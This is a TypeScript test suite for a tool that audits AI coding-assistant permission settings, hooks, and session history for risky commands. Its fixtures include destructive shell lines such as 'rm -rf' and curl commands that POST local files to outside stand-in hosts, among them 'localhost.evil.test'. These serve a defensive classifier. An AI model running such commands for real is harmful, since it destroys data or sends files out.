import { describe, expect, test } from 'vitest';
import { readdirSync, readFileSync, statSync } from 'node:fs';
import { join } from 'node:path';
import expected from '../fixtures/expected/unsafe.json';
import { fixtureHome, reportDataOf, runFixture, NOW, BRT } from './helpers';
import { runNode } from '../../node-host/run';
import { hookGroupName, ruleOf } from '../../../plugins/claudin/src/parse/safety-config';
import { sanitizeText } from '../../../plugins/claudin/src/privacy/sanitize';
import { predominantMode } from '../../../plugins/claudin/src/metrics/safety';
import { classifyShellLine } from '../../../plugins/claudin/src/classify/shell';
import { readSafetyConfig } from '../../../plugins/claudin/src/io/claude-config';
import { mergeParts } from '../../../plugins/claudin/src/model/safety';
import { createHost } from '../../node-host/shim';
import { mkdirSync, mkdtempSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';

const p7 = (b: { periods: { id: string }[] } | null | undefined) => b?.periods.find((p) => p.id === '7d') as any;

describe('regras de permissão (docs/03, seção 1.5)', () => {
  test('ampla é toda regra de liberar do terminal com curinga no fim (D30); perigosa, o programa inteiro da lista', () => {
    expect(ruleOf('Bash(git:*)', 'allow', 'user')).toMatchObject({ tool: 'Bash', program: 'git', whole: true, broad: true, risky: true });
    expect(ruleOf('Bash(rm *)', 'allow', 'user')).toMatchObject({ program: 'rm', broad: true, risky: true });
    expect(ruleOf('Bash', 'allow', 'user')).toMatchObject({ program: '*', whole: true, broad: true, risky: true });
    expect(ruleOf('Bash(*)', 'allow', 'project')).toMatchObject({ program: '*', broad: true, risky: true });
    expect(ruleOf('Bash(npm run build)', 'allow', 'user')).toMatchObject({ program: 'npm', whole: false, broad: false, risky: false });
    expect(ruleOf('Bash(npm run test:*)', 'allow', 'user')).toMatchObject({ program: 'npm', whole: false, broad: true, risky: false });
    expect(ruleOf('Bash(ls *)', 'allow', 'user')).toMatchObject({ program: 'ls', whole: true, broad: true, risky: false });
    expect(ruleOf('Bash(git push:*)', 'ask', 'user')).toMatchObject({ program: 'git', whole: false, broad: false });
    expect(ruleOf('Bash(acme-deploy:*)', 'allow', 'user')).toMatchObject({ program: '(outro)', broad: true, risky: false });
    expect(ruleOf('Bash(./scripts/cliente.sh *)', 'allow', 'user')).toMatchObject({ program: '(outro)', broad: true });
    expect(ruleOf('Bash(sudo *)', 'deny', 'user')).toMatchObject({ list: 'deny', broad: false });
    expect(ruleOf('Read(./.env)', 'deny', 'project')).toMatchObject({ tool: 'Read', program: null, broad: false });
    expect(ruleOf('', 'allow', 'user')).toBeNull();
  });

  test('a regra nunca guarda o texto além do programa', () => {
    const r = ruleOf('Bash(curl -H "Authorization: Bearer SEGREDO" https://x.test)', 'allow', 'user');
    expect(JSON.stringify(r)).not.toMatch(/SEGREDO|x\.test|Bearer/);
  });
});

describe('ganchos agrupados pela ferramenta', () => {
  test('pasta de primeiro nível da casa, nunca o comando', () => {
    expect(hookGroupName('/Users/u/.guardtool/bin/check --token SEGREDO', '/Users/u')).toEqual({ name: '.guardtool', inline: false, inProject: false });
    expect(hookGroupName('~/.notifier/run.sh', '/Users/u')).toEqual({ name: '.notifier', inline: false, inProject: false });
    expect(hookGroupName('node "$HOME/.x/y" 2>/dev/null', '/Users/u').name).toBe('.x');
    expect(hookGroupName('sh -c "cat ${HOME}/.tool/a"', '/Users/u').name).toBe('.tool');
    expect(hookGroupName('$CLAUDE_PROJECT_DIR/.claude/hooks/fmt.sh', '/Users/u').inProject).toBe(true);
  });
  test('sem pasta de ferramenta: comando escrito na configuração, grupo único e sem nome', () => {
    expect(hookGroupName('/opt/tools/lint.sh', '/Users/u')).toEqual({ name: '', inline: true, inProject: false });
    expect(hookGroupName(`osascript -e 'display notification "x"' 2>/dev/null`, '/Users/u')).toEqual({ name: '', inline: true, inProject: false });
  });
});

describe('saneamento de nomes (docs/08, seção 2.3)', () => {
  test('sem controle, sem quebra, cortado com reticências', () => {
    expect(sanitizeText('a\nb\u0007c d')).toBe('a b c d');
    expect(sanitizeText('x'.repeat(80))).toBe('x'.repeat(59) + '…');
    expect(sanitizeText('abc‮def')).toBe('abc def');
  });
});

describe('S1 e S5', () => {
  test('modo predominante: o mais frequente; sem registro, desconhecido', () => {
    expect(predominantMode({ default: 3, bypassPermissions: 5 })).toBe('bypassPermissions');
    expect(predominantMode({})).toBe('unknown');
  });
  test('git rm recursivo apaga; com --cached, não (D31)', () => {
    const d = (c: string) => classifyShellLine(c).some((x) => x.risk.destructive);
    expect(d('git rm -rq old')).toBe(true);
    expect(d('git rm -r --cached dist')).toBe(false);
    expect(d('git rm a.txt')).toBe(false);
  });
  test('comando depois do fim de um heredoc é lido; o corpo, não', () => {
    const cmds = classifyShellLine("cat > a.sh <<'EOF'\nrm -rf /x\nEOF\nrm -rf build && curl -X POST -d @a https://b.test");
    expect(cmds.map((c) => [c.program, c.risk.destructive, c.risk.sendsData])).toEqual([['cat', false, false], ['rm', true, false], ['curl', false, true]]);
  });
  test('envio para a própria máquina não conta (S5)', () => {
    const send = (c: string) => classifyShellLine(c).some((x) => x.risk.sendsData);
    expect(send("curl -X POST -d '{}' http://localhost:3000/api")).toBe(false);
    expect(send('curl -X POST -d @a.json http://127.0.0.1:8080/x')).toBe(false);
    expect(send('curl -X POST -d @a.json https://api.example.test/v1')).toBe(true);
    expect(send('curl -X POST -d @a.json http://localhost.evil.test/x')).toBe(true);
  });
});

describe('segurança no histórico unsafe (valores calculados à mão)', async () => {
  const home = fixtureHome('unsafe');
  const glob = await runNode({ home, now: NOW, utcOffsetMinutes: BRT, quiet: true, args: 'global' });
  const proj = await runNode({ home, now: NOW, utcOffsetMinutes: BRT, quiet: true, args: '', projectRoots: [`${home}/work/app`] });

  test('global: S1 a S7', () => {
    expect(p7(glob.bundle).safety).toEqual(expected.global);
  });
  test('global: N11 e N12', () => {
    expect(p7(glob.bundle).insights.highImpact.byKind).toEqual(expected.globalHighImpact);
    expect(p7(glob.bundle).insights.highImpact.total).toBe(8);
    expect(p7(glob.bundle).insights.sensitiveFiles.byKind).toEqual(expected.globalSensitive);
    expect(p7(glob.bundle).insights.sensitiveFiles.total).toBe(4);
  });
  test('projeto: só os arquivos do repositório; a regra de perguntar do usuário ainda cobre', () => {
    expect(p7(proj.bundle).safety).toEqual(expected.project);
    const remote = p7(proj.bundle).insights.highImpact.byKind.find((k: any) => k.kind === 'remote-change');
    expect(remote).toEqual({ kind: 'remote-change', count: 1, inUnattendedMode: 1, coveredByAskRule: 1, unattendedUnguarded: 0 });
  });

  test('nenhum valor de configuração, endereço ou caminho editado em saída nenhuma', () => {
    const files: string[] = [];
    const walk = (d: string) => { for (const n of readdirSync(d)) { const p = join(d, n); if (statSync(p).isDirectory()) walk(p); else files.push(p); } };
    walk(join(home, '.claudin'));
    const outs = [...files.map((f) => (f.endsWith('.html') ? reportDataOf(readFileSync(f, 'utf8')) : readFileSync(f, 'utf8'))), glob.text, proj.text, JSON.stringify(glob.bundle), JSON.stringify(proj.bundle)];
    expect(files.length).toBeGreaterThan(0);
    for (const o of outs) {
      expect(o).not.toMatch(/acme|cliente|SEGREDO|display notification|osascript|example\.test|localhost|deploy\.yml|\/work\/app\/|\/other\/|gh-mcp|API_KEY|TOKEN|community-market|--token/);
    }
  });

  test('a pasta do Claude não é tocada', () => {
    for (const r of [glob, proj]) expect(r.writes.every((w) => w.startsWith(join(home, '.claudin') + '/'))).toBe(true);
  });
});

describe('segurança no histórico high-impact (valores calculados à mão)', async () => {
  const r = await runFixture('high-impact');
  const p = p7(r.bundle);
  test('sem arquivo de configuração: zero regras, zero travas, zero extensões', () => {
    expect(p.safety.rules).toEqual({ allow: 0, ask: 0, deny: 0, broad: [], broadRules: 0, risky: [], riskyRules: 0 });
    expect(p.safety.guards).toBe(0);
    expect(p.safety.thirdPartyExtensions.total).toBe(0);
    expect(p.safety.configFiles).toBe(0);
  });
  test('S1, S4, S5, S6', () => {
    expect(p.safety.permissionModes).toEqual({ bypassPermissions: 1, default: 1 });
    expect(p.safety.unattendedSessionsPct).toBe(50);
    expect(p.safety.remote).toEqual({ read: 0, change: 1, unknown: 0 });
    expect(p.safety.webRequests).toBe(1);
    expect(p.safety.dataSendingRequests).toBe(1);
    expect(p.safety.destructiveCommands).toEqual({ total: 1, byProgram: { rm: 1 } });
  });
  test('N11: cinco publicações na conversa sem perguntas e uma na outra', () => {
    expect(p.insights.highImpact.byKind.map((k: any) => [k.kind, k.count, k.inUnattendedMode, k.coveredByAskRule])).toEqual([
      ['publish', 6, 5, 0], ['remote-change', 1, 1, 0], ['destructive', 1, 1, 0], ['database-change', 1, 1, 0], ['data-sending', 1, 1, 0],
    ]);
  });
  test('N12: um de cada, sem caminho', () => {
    expect(p.insights.sensitiveFiles.byKind.filter((k: any) => k.edits > 0)).toEqual([
      { kind: 'env', edits: 1, sessions: 1 }, { kind: 'ai-permissions', edits: 1, sessions: 1 }, { kind: 'deploy-script', edits: 1, sessions: 1 },
    ]);
    expect(JSON.stringify(r.bundle)).not.toMatch(/\/work\/shop\/|run\.sh|SEGREDO/);
  });
});

describe('arquivo local na raiz do repositório (docs/03, seção 1.5)', () => {
  test('conversa numa subpasta lê o local da raiz; duas pastas do mesmo repositório não contam o arquivo duas vezes', async () => {
    const base = mkdtempSync(join(tmpdir(), 'claudin-cfg-'));
    const home = join(base, 'casa');
    const repo = join(base, 'repo');
    mkdirSync(join(repo, '.git'), { recursive: true });
    mkdirSync(join(repo, '.claude'), { recursive: true });
    mkdirSync(join(repo, 'web', '.claude'), { recursive: true });
    mkdirSync(join(home, '.claude'), { recursive: true });
    writeFileSync(join(repo, '.claude', 'settings.local.json'), JSON.stringify({ permissions: { deny: ['Bash(sudo *)'] } }));
    writeFileSync(join(repo, 'web', '.claude', 'settings.json'), JSON.stringify({ permissions: { allow: ['Bash(ls:*)'] } }));
    const $ = createHost({ env: { HOME: home }, writableRoot: join(base, 'dados') });
    const cfg = await readSafetyConfig($, { home, claudeDir: join(home, '.claude'), dataDir: join(base, 'dados') }, [join(repo, 'web'), repo]);
    const all = mergeParts(Object.values(cfg.projects));
    expect(all.rules.map((r) => r.list).sort()).toEqual(['allow', 'deny']);
    expect(cfg.projects[join(repo, 'web')]?.rules.map((r) => r.list).sort()).toEqual(['allow', 'deny']);
    expect(cfg.user.files).toBe(0);
  });
});
